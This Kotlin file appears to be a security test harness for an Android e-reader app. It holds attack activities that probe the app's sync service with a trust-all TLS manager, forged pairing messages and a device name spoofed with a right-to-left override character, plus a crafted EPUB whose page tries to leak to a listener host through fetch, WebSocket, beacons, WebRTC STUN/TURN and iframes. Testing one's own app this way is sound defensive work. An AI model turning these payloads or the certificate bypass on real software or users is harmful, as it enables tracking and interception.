package test.saldirgan

import android.annotation.SuppressLint
import android.app.Activity
import android.content.ContentProvider
import android.content.ContentValues
import android.content.Intent
import android.database.Cursor
import android.database.MatrixCursor
import android.net.Uri
import android.os.Bundle
import android.os.ParcelFileDescriptor
import android.provider.OpenableColumns
import android.util.Log
import android.webkit.WebView
import io.github.tekno5005.ecreader.sync.DeviceIdentity
import io.github.tekno5005.ecreader.sync.PairingTalk
import io.github.tekno5005.ecreader.sync.wrap
import java.io.DataInputStream
import java.io.DataOutputStream
import java.io.File
import java.net.InetSocketAddress
import java.net.Socket
import java.security.cert.X509Certificate
import java.util.zip.ZipEntry
import java.util.zip.ZipOutputStream
import javax.net.ssl.SSLContext
import javax.net.ssl.X509TrustManager
import kotlin.concurrent.thread

/** am start -n test.saldirgan/.Attack --es mode sync --es host 10.0.2.16 --ei port 1234 */
class Attack : Activity() {
    override fun onCreate(b: Bundle?) { super.onCreate(b); go(intent) }
    override fun onNewIntent(i: Intent) { super.onNewIntent(i); go(i) }
    private fun go(i: Intent) {
        val mode = i.getStringExtra("mode")!!; val host = i.getStringExtra("host")!!; val port = i.getIntExtra("port", 0)
        thread {
            val r = try { run(mode, host, port) } catch (e: Throwable) { "HATA ${e.javaClass.simpleName}: ${e.message}" }
            Log.i("SALDIRI", "$mode -> $r")
        }
    }
    private fun plain(host: String, port: Int) = Socket().apply { connect(InetSocketAddress(host, port), 5000); soTimeout = 15000 }
    private fun run(mode: String, host: String, port: Int): String {
        when (mode) {
            "plain" -> plain(host, port).use { it.outputStream.write("GET / HTTP/1.1\r\n\r\n".toByteArray()); return "bayt=" + it.inputStream.readBytes().size }
            "nocert" -> {
                val all = object : X509TrustManager {
                    override fun checkClientTrusted(c: Array<X509Certificate>, a: String?) = Unit
                    override fun checkServerTrusted(c: Array<X509Certificate>, a: String?) = Unit
                    override fun getAcceptedIssuers(): Array<X509Certificate> = emptyArray()
                }
                val s = SSLContext.getInstance("TLS").apply { init(null, arrayOf(all), null) }.wrap(plain(host, port))
                s.startHandshake(); s.outputStream.write(ByteArray(64)); return "KABUL bayt=" + s.inputStream.read()
            }
        }
        val me = DeviceIdentity()
        val s = me.tls { true }.wrap(plain(host, port)); s.startHandshake()
        val input = DataInputStream(s.inputStream); val output = DataOutputStream(s.outputStream)
        if (mode == "sync") { val j = "{\"format\":\"ecreader-sync\",\"version\":1}".toByteArray(); output.writeInt(j.size); output.write(j); output.flush(); return "KABUL boyut=" + input.readInt() }
        val talk = PairingTalk(input, output, me.id, DeviceIdentity.peerOf(s), true)
        if (mode == "pairbad") { output.write(ByteArray(32) { 1 }); output.flush(); input.readFully(ByteArray(32)); output.write(ByteArray(32) { 2 }); output.flush(); output.writeUTF("Sahte"); return "KABUL ad=" + input.readUTF() }
        val code = talk.agreeOnCode(); val name = talk.exchangeNames("Sahte\u202E tablet")
        Log.i("SALDIRI", "kod $code ad $name")
        talk.sendAnswer(true)
        s.soTimeout = 120000
        return "yanit=" + talk.receiveAnswer()
    }
}

const val HOST = "10.0.2.2"
/** Her yol ayri kapi: 9001 img, 9002 fetch, 9003 websocket, 9004 preconnect, 9005 iframe, 9006 beacon, 9007 css/font, 9008 manifestteki uzak dosya, 9009 eventsource, 9010/udp stun, 9011 script, 9012 tcp turn */
val PAGE = """<?xml version="1.0" encoding="utf-8"?><html xmlns="http://www.w3.org/1999/xhtml"><head><title>Sizinti</title>
<link rel="preconnect" href="https://$HOST:9004"/><link rel="stylesheet" href="https://$HOST:9007/a.css"/><script src="https://$HOST:9011/a.js"></script><script src="/readium/scripts/kotu.js"></script><script src="kotu.js"></script></head>
<body><p>Sizinti denemesi.</p><img src="https://$HOST:9001/a.png" alt=""/><img src="https://$HOST:9008/uzak.jpg" alt=""/><iframe src="https://$HOST:9005/"></iframe>
<p id="d">betik yok</p><script><![CDATA[
var d=document.getElementById('d'); d.textContent='betik var';
function t(n,f){try{f();d.textContent+=' '+n;}catch(e){d.textContent+=' '+n+'!';}}
t('img',function(){new Image().src='https://$HOST:9001/b.png'});
t('fetch',function(){fetch('https://$HOST:9002/').catch(function(){})});
t('ws',function(){new WebSocket('wss://$HOST:9003/')});
t('beacon',function(){navigator.sendBeacon('https://$HOST:9006/','x')});
t('es',function(){new EventSource('https://$HOST:9009/')});
t('rtc',function(){var p=new RTCPeerConnection({iceServers:[{urls:'stun:$HOST:9010'},{urls:'turn:$HOST:9012?transport=tcp',username:'a',credential:'b'}]});p.createDataChannel('x');p.createOffer().then(function(o){return p.setLocalDescription(o)});window.p=p;});
function rtc(w,k){var p=new w.RTCPeerConnection({iceServers:[{urls:'stun:$HOST:'+k}]});p.createDataChannel('x');p.createOffer().then(function(o){return p.setLocalDescription(o)});window['p'+k]=p;}
t('bos-iframe',function(){var f=document.createElement('iframe');document.body.appendChild(f);rtc(f.contentWindow,9014)});
t('srcdoc',function(){var f=document.createElement('iframe');f.srcdoc='<p>x</p>';f.onload=function(){try{rtc(f.contentWindow,9015)}catch(e){}};document.body.appendChild(f)});
]]></script></body></html>"""

/** Denetim: ayni sayfa, engelsiz WebView'da. Dinleyici her yolu gorebiliyor mu? */
class OpenWeb : Activity() {
    @SuppressLint("SetJavaScriptEnabled")
    override fun onCreate(b: Bundle?) {
        super.onCreate(b)
        val w = WebView(this); w.settings.javaScriptEnabled = true; setContentView(w)
        w.loadDataWithBaseURL("https://ornek.invalid/", PAGE, "application/xhtml+xml", "utf-8", null)
    }
}

class SendBook : Activity() {
    override fun onCreate(b: Bundle?) {
        super.onCreate(b)
        startActivity(Intent(Intent.ACTION_VIEW).setDataAndType(Uri.parse("content://test.saldirgan.media/x/" + intent.getStringExtra("id")), "application/epub+zip")
            .addFlags(Intent.FLAG_GRANT_READ_URI_PERMISSION).setPackage("io.github.tekno5005.ecreader"))
        finish()
    }
}

class Books : ContentProvider() {
    private fun epub(): ByteArray = java.io.ByteArrayOutputStream().also { o ->
        val files = listOf(
            "mimetype" to "application/epub+zip",
            "META-INF/container.xml" to """<?xml version="1.0"?><container version="1.0" xmlns="urn:oasis:names:tc:opendocument:xmlns:container"><rootfiles><rootfile full-path="c.opf" media-type="application/oebps-package+xml"/></rootfiles></container>""",
            "c.opf" to """<?xml version="1.0"?><package xmlns="http://www.idpf.org/2007/opf" version="3.0" unique-identifier="i"><metadata xmlns:dc="http://purl.org/dc/elements/1.1/"><dc:identifier id="i">sizinti-1</dc:identifier><dc:title>Sizinti</dc:title><dc:language>tr</dc:language></metadata><manifest><item id="a" href="a.xhtml" media-type="application/xhtml+xml" properties="scripted remote-resources"/><item id="b" href="b.xhtml" media-type="application/xhtml+xml"/><item id="k1" href="readium/scripts/kotu.js" media-type="application/javascript"/><item id="k2" href="kotu.js" media-type="application/javascript"/><item id="u" href="https://$HOST:9008/uzak.jpg" media-type="image/jpeg"/></manifest><spine><itemref idref="a"/><itemref idref="b"/></spine></package>""",
            "a.xhtml" to PAGE,
            "b.xhtml" to """<html xmlns="http://www.w3.org/1999/xhtml"><head><title>Iki</title></head><body><p>${"Uzun metin. ".repeat(3000)}</p></body></html>""",
            "readium/scripts/kotu.js" to "addEventListener('load',function(){document.getElementById('d').textContent+=' taklit-yol'});",
            "kotu.js" to "addEventListener('load',function(){document.getElementById('d').textContent+=' dosya'});",
        )
        ZipOutputStream(o).use { z -> files.forEach { (n, t) -> z.putNextEntry(ZipEntry(n).apply { time = 1_700_000_000_000 }); z.write(t.toByteArray()); z.closeEntry() } }
    }.toByteArray()
    private fun fixed(): ByteArray = java.io.ByteArrayOutputStream().also { o ->
        val n = 1..4
        val files = listOf(
            "mimetype" to "application/epub+zip",
            "META-INF/container.xml" to """<?xml version="1.0"?><container version="1.0" xmlns="urn:oasis:names:tc:opendocument:xmlns:container"><rootfiles><rootfile full-path="c.opf" media-type="application/oebps-package+xml"/></rootfiles></container>""",
            "c.opf" to """<?xml version="1.0"?><package xmlns="http://www.idpf.org/2007/opf" version="3.0" unique-identifier="i" prefix="rendition: http://www.idpf.org/vocab/rendition/#"><metadata xmlns:dc="http://purl.org/dc/elements/1.1/"><dc:identifier id="i">sabit-1</dc:identifier><dc:title>Sabit</dc:title><dc:language>tr</dc:language><meta property="rendition:layout">pre-paginated</meta><meta property="rendition:spread">auto</meta></metadata><manifest>${n.joinToString("") { "<item id=\"p$it\" href=\"p$it.xhtml\" media-type=\"application/xhtml+xml\"/>" }}</manifest><spine>${n.joinToString("") { "<itemref idref=\"p$it\"/>" }}</spine></package>""",
        ) + n.map { "p$it.xhtml" to """<html xmlns="http://www.w3.org/1999/xhtml"><head><title>S$it</title><meta name="viewport" content="width=600, height=800"/></head><body style="margin:0;width:600px;height:800px;background:#cde"><h1 style="font-size:80px;padding:200px 40px">Sabit $it</h1><p id="d" style="font-size:40px">betik yok</p><script>document.getElementById('d').textContent='betik var'</script></body></html>""" }
        ZipOutputStream(o).use { z -> files.forEach { (n, t) -> z.putNextEntry(ZipEntry(n).apply { time = 1_700_000_000_000 }); z.write(t.toByteArray()); z.closeEntry() } }
    }.toByteArray()
    override fun onCreate() = true
    override fun getType(u: Uri) = "application/epub+zip"
    override fun query(u: Uri, p: Array<String>?, s: String?, a: Array<String>?, o: String?): Cursor =
        MatrixCursor(arrayOf(OpenableColumns.DISPLAY_NAME)).apply { addRow(arrayOf(if (u.lastPathSegment == "f") "Sabit.epub" else "Sizinti.epub")) }
    override fun openFile(u: Uri, mode: String): ParcelFileDescriptor {
        val f = File(context!!.cacheDir, "x.epub").apply { writeBytes(if (u.lastPathSegment == "f") fixed() else epub()) }
        return ParcelFileDescriptor.open(f, ParcelFileDescriptor.MODE_READ_ONLY)
    }
    override fun insert(u: Uri, v: ContentValues?): Uri? = null
    override fun delete(u: Uri, s: String?, a: Array<String>?) = 0
    override fun update(u: Uri, v: ContentValues?, s: String?, a: Array<String>?) = 0
}
